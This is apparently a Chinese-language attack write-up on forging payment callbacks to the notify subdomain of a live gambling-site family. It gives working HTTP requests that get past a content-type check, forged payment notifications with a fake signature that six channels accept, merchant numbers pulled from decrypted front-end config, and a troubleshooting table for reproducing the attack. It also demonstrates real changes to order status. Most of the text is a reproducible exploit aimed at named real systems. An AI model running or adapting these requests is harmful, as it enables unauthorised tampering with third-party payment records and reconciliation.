# hGame / 7000 系通知子域 `/notify/{ch}Notify/pay` 多渠道回调：内容类型断言可绕 + 零验签 + 订单存在性不校验

## 适用面 / 前置
- 7000 系博彩站群（`/open/**` 开放接口 + Vue/Vite H5 前端 + 独立通知子域 `notify-<region>.<family>.link`）。
- 本轮实测实例：`notify-asia.2133bet.link`（CloudFront 前置 → Spring Boot，`/notify` 前缀路由）。
- 零账号、零 Cookie、零 Authorization、零 IP 白名单、无需 `matrix` 后缀 —— `/notify` 根前缀被显式放行，不在 `/api` 的 3DES + 签名网关管辖内。
- 需要：一个**库内已存在**的本地充值单号（自建普通会员在 `/open/userRechargeRecord/userFindPage` 分页取即可）。
- 必须 `curl -sk --noproxy '*' --http1.1` 直连（走本地代理会拿到 CDN 假阴性），串行 pacing ≥3s。

## 结论速览
1. **契约被打破**：handler 前置只做「`Content-Type` 必须是 `application/json`」这一条内容类型断言；form / 无 CT / text-plain / xml 一律 `5003`，改成 json 后连 `{}` 空体都能进业务层。
2. **零验签**：用 runtimeConfig 解出的**真实**商户号配必然错误的 `sign` 发单，6/6 渠道全部放行并回各自原生 ACK。
3. **订单存在性不校验**：`{}`、真实单号、纯假单号三者响应**逐字节相同**（本族与 allonepay 的 `fail`/`success` 二分不同，**不能**用 ACK 判断订单是否命中）。
4. **真实写副作用**：对自建账号的 `payFail` 单投伪造通知，1.04s 内回读 `cstatus: payFail → paying`。
5. **上界是 `paying`**：永不 `paySuccess`，`balance` / `userVipCanDrawBalance` 全程 0.0 ⇒ **不构成伪造入金**，只构成状态伪造 / 对账污染。

## ① 契约破解：内容类型断言（决定性，可复现）
```
POST /notify/fenDpayNotify/pay HTTP/1.1
Host: notify-<region>.<family>.link
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

(空体)
→ HTTP/1.1 200 / 63B
{"verify":{"sign":"5003","desc":"HTTP content type exception"}}
```
```
POST /notify/fenDpayNotify/pay HTTP/1.1
Host: notify-<region>.<family>.link
Content-Type: application/json

{}
→ HTTP/1.1 200 / 7B
success
```
六渠道同法翻转（form 态 → json 态）：

| 路由 | form / 无 CT | `application/json` |
|---|---|---|
| `/notify/fenDpayNotify/pay` | 200 / 63B / `5003` | 200 / 7B / `success` |
| `/notify/fixPayNotify/pay`   | 200 / 63B / `5003` | 200 / 7B / `SUCCESS` |
| `/notify/pay4zNotify/pay`    | 200 / 63B / `5003` | 200 / 7B / `success` |
| `/notify/axPayNotify/pay`    | 200 / 63B / `5003` | 200 / 7B / `success` |
| `/notify/fzPayNotify/pay`    | 200 / 63B / `5003` | 200 / 2B / `ok` |
| `/notify/sqPayNotify/pay`    | 000000 / 6B | 200 / 6B / `000000`（不读 body） |

注意 `5003` 是**路由已命中**的证明（真不存在的路由回 `404`），所以这不是「打错路径」。

### 负控与解析错误区分
```
POST /notify/zzzneg002fd95c   (Content-Type: application/json, {})
→ 404 / 44B  {"verify":{"sign":"404","desc":"not found"}}
```
```
畸形 JSON：'{"a":'  /  '[]'  /  '"x"'
→ 200 / 76B  {"verify":{"sign":"5002","desc":"request parameter format parse exception"}}
```
三态可分成 **404（路由不存在） / 5002（解析失败，已进解析层） / 渠道原生 ACK（已进业务层）**。
`text/plain`、`application/xml`、无 `Content-Type`、`form+charset` 恒 `63B/5003`。

## ② 零验签（决定性）
用 `/open/v2/site/runtimeConfig`（前端硬编码 3DES-ECB 密钥两层解密，密钥随构建轮换须现取，见 kb#1322）里的**真实**商户号与真实密钥，配必然错误的
`sign="DEADBEEF000000000000000000000000"`，发本账号真实单号：

| 路由 | 真实商户号形态 | 结果 |
|---|---|---|
| `fenDpayNotify/pay` | 兼容数字商户号 | 200 / 7B `success` |
| `fixPayNotify/pay`  | 6 位字母数字商户号 | 200 / 7B `SUCCESS` |
| `pay4zNotify/pay`   | 6 位数字商户号 | 200 / 7B `success` |
| `axPayNotify/pay`   | 任意串（未在配置中的占位商户号也放行） | 200 / 7B `success` |
| `fzPayNotify/pay`   | 7 位数字商户号 | 200 / 2B `ok` |
| `sqPayNotify/pay`   | 14 位数字商户号 | 200 / 6B `000000` |

若任一 handler 的验签生效，错签必然被拒 —— **6/6 全部放行**。商户密钥原值已脱敏（`<REDACTED>`），复现时从 runtimeConfig 现取。

## ③ 订单号不参与校验
`POST /notify/fenDpayNotify/pay`（json）三态同发，输出逐字节相同：

| 载荷 | 结果 |
|---|---|
| `{}` | 200 / 7B `success` |
| `{"orderNo":"<真实单号>","amount":"1.00","status":"SUCCESS","merchantNo":"<真实商户号>"}` | 200 / 7B `success` |
| `{"orderNo":"<同长度纯假单号>",...同上...}` | 200 / 7B `success` |

⇒ 不校验订单是否存在、是否属于该商户、金额是否一致。

## ④ 真实副作用：`payFail → paying`（决定性）
基线：自建账号 5 笔 1.00 USD 单，全部 `payFail`，`fail_msg = "Upstream channel error: [10007] 账号被锁定"`。

对仍 `payFail` 的单投 fixPay 伪造通知：
```
POST /notify/fixPayNotify/pay  (Content-Type: application/json)
{"orderNo":"<单号>","merchantOrderNo":"<同>","out_trade_no":"<同>","trade_no":"<同>",
 "merchantNo":"<runtimeConfig 真商户号>","amount":"1.00","payAmount":"1.00","money":"1.00",
 "status":"SUCCESS","tradeStatus":"SUCCESS","orderStatus":"SUCCESS","currency":"USD",
 "timestamp":"<ms>","sign":"DEADBEEF000000000000000000000000","signType":"MD5"}
→ 200 / 7B  SUCCESS
```
紧随回读 `POST /open/userRechargeRecord/userFindPage`：
- t=1.04s，该单 `cstatus: payFail → paying`，`fail_msg` 仍保留原上游报错文案；
- 同批另一单亦 `payFail → paying`。

**无自动重试对照**：45 秒零请求，前后两次快照逐条一致（1 单恒 `paying`、其余 4 单恒 `payFail`）。

> 本族与 allonepay 的差异：allonepay 命中后会回填服务端自生成的 `channelOrderNo`，本族未见回填，只有状态位变化。

## ⑤ 上界：封顶 `paying`，零资金
- `paying` 之后对同批再投全别名载荷（含 `pay4z`/`axPay`/`fzPay`/`sqPay`），并在 +15s/+45s/+105s 轮询，`cstatus` 恒 `paying` 或恒 `payFail`，**无一次前进到 `paySuccess`**。
- 全程 `POST /open/userAccount/findByUserId` → `balance=0.0`、`bet_balance=70.0`、`userVipCanDrawBalance=0.0`，写前写后**逐字节相同**。
- 提现门未触发（无正向余额，无需试 `payouts`）。

## ⑥ payout 侧唯一异常分支
```
POST /notify/pay4zNotify/payout  (json, 全字段)
→ 200 / 48B  {"verify":{"sign":"5000","desc":"system error"}}   (1.35s)
```
其余 payout 均返纯 ACK。该分支是本族唯一打开真实业务逻辑并抛内部异常处，最可能作为必填字段的发现入口。

## ⑦ 与同主机 allonepay 条目的区别（别混写）
| | 本族 `/notify/{ch}Notify/pay` | allonepay `/notify/allonepay/payNotify` |
|---|---|---|
| 路由族 | 6 个渠道各一条 `…Notify/pay` | 单路由 `payNotify` + `payoutNotify` |
| Content-Type 门 | **有 5003 断言**，可被 json 翻转 | 无此断言 |
| 假单号 | ACK 与真单号**相同**（不判存在性） | `fail` vs `success` 二分 |
| 写副作用 | `payFail → paying` | `payFail → paying` + 回填 `channelOrderNo` |
| 上界 | 封顶 `paying`，余额不增 | 同上 |

两者共享同一通知子域与同一后端，但缺陷面不同，报告里应分别列。

## ⑧ 边界与归因（诚实口径）
- 全程只打 `notify-<region>.<family>.link` 自身，**未向任何支付商域**（`kspay.shop` / `pay.paythere.top` / `saas.pay4z.com` / `api.sqpay555.com` / `uat-pf.dkpaypro.com` 等）发请求。
- 账号被同任务其他意图并发使用，`paying` 迁移无法做 100% 隔离归因；但「45s 空闲无变化 + 请求后 1.04s 内迁移」构成强时间耦合，判为 **observed** 而非 confirmed。
- 无 `traffic_id`：全部本机 curl 直连（未走采集代理），原始报文按 note 落盘可逐条复核。
- **结论口径**：零鉴权 + 零验签 + 真实本地订单状态写入 = 成立（high）；**余额增加 / 可提现 = 未成立**。不得表述为「伪造入金成功」。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 恒 `63B / 5003` | Content-Type 用了 form / text-plain / xml / 无 CT；必须 `application/json` |
| `404 {"sign":"404"}` | 路由名拼错（`…Notify` 大小写敏感、`/pay` 后缀不能少），或该通知网关未挂载此渠道 |
| `5002` | JSON 语法错误，还没进业务层 |
| 打主站域 `/notify/...` → 403 CloudFront | 必须打 `notify-<region>` 子域 |
| `000` / TLS EOF | 没加 `--noproxy '*'`，或用了不支持的 TLS 版本 |
| 200 ACK 但订单不变 | ACK 不代表命中（本族对假单号也回 ACK）；须回读 `cstatus` 才算证据 |
| 到了 `paying` 但余额不变 | **正常**：上界就是 `paying`，`paying→paySuccess` 由上游异步流程/对账驱动 |